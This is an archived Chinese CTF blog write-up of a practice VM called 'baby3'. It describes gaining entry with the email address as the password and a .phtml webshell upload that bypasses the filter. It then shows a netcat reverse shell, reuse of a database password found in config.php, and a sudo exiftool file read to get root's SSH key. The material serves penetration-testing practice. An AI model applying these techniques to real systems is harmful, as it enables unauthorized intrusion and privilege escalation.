---
title: 群友靶机baby3
author: Kwansh_RL
blog_name: Kwansh_RL's blog
blog_url: https://3a0.top/
source_url: https://3a0.top/p/%E7%BE%A4%E5%8F%8B%E9%9D%B6%E6%9C%BAbaby3
published_at: '2025-10-19'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Cyberspace Security
- CTF
- Web Security
- AI Security
- Penetration Testing
- Offensive
- 靶机
summary: baby系列第三弹
license: 版权归原作者所有
content_hash: sha256:65be8a913b81581d81f471b910bf130d20f676309feffd6c2112841252fb6af6
---

> **原文标题**：群友靶机baby3
> **作者 / 博客**：Kwansh_RL（[Kwansh_RL's blog](https://3a0.top/)）
> **原文链接**：<https://3a0.top/p/%E7%BE%A4%E5%8F%8B%E9%9D%B6%E6%9C%BAbaby3>
> **发布日期**：2025-10-19 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

这里是有一个说需要我们先设置好跳转到baby3.dsz的东西，也就是靶机的web服务需要配置hosts域名，但是我之前打的时候已经设置好了，这里复现的时候就不掩饰了

扫描可以得到email.txt，发现里面说不要用邮箱当密码，同时也提供了邮箱admin@baby3.dsz那估计就是让我们把邮箱当密码登录了

直接登录

成功登录进去之后，浏览页面发现一个文件上传点，提交一句话木马弹shell ，.php后缀会被过滤，改为.phtml，成功上传

```bash
┌──(root㉿kali)-[/home/kali]
└─# nc -lnvp 7777
listening on [any] 7777 ...
connect to [192.168.56.102] from (UNKNOWN) [192.168.56.111] 56342
bash: cannot set terminal process group (422): Inappropriate ioctl for device
bash: no job control in this shell
www-data@Baby3:/var/www/baby3.dsz/uploads$
```

成功弹到shell

```bash
www-data@Baby3:/var/www/baby3.dsz$ ls -lt
ls -lt
total 7900
drwxr-xr-x  6 www-data www-data    4096 Oct 22 04:39 uploads
-rw-r--r--  1 www-data www-data   12386 Oct 17 22:04 index.php
-r--r--r--  1 www-data www-data     379 Oct 17 22:03 config.php
drwxr-xr-x  9 www-data www-data    4096 Oct 17 22:03 assets
drwxr-xr-x  4 www-data www-data    4096 Oct 17 22:03 tmp
drwxr-xr-x  2 www-data www-data    4096 Oct 17 22:03 doc
drwxr-xr-x 12 www-data www-data    4096 Oct 17 22:03 lib
drwxr-xr-x 15 www-data www-data    4096 Oct 17 22:03 modules
-rw-r--r--  1 www-data www-data    1359 Oct 17 22:03 moduleinterface.php
-rw-r--r--  1 www-data www-data    1150 Oct 17 22:03 favicon_cms.ico
drwxr-xr-x  6 www-data www-data    4096 Oct 17 22:03 admin
-rwxr-xr-x  1 www-data www-data 8029730 Oct 17 21:59 cmsms-2.2.22-install.php
```

看到一个config.php近期被更改过，看看

```bash
www-data@Baby3:/var/www/baby3.dsz$ cat config.php
cat config.php
<?php
# CMS Made Simple Configuration File
# Documentation: https://docs.cmsmadesimple.org/configuration/config-file/config-reference
#
$config['dbms'] = 'mysqli';
$config['db_hostname'] = 'localhost';
$config['db_username'] = 'cms_user';
$config['db_password'] = 'StrongPassword123!';
$config['db_name'] = 'cms_db';
$config['db_prefix'] = 'cms_';
$config['timezone'] = 'UTC';
?>
```

```bash
su welcome
Password: StrongPassword123!
id
uid=1000(welcome) gid=1000(welcome) groups=1000(welcome)
```

切过来了，检查sudo -l

```bash
sudo -l
Matching Defaults entries for welcome on Baby3:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User welcome may run the following commands on Baby3:
    (ALL) NOPASSWD: /usr/bin/exiftool
```

exiftool可以使用，查手册
读取rsakey，直接登录root即可
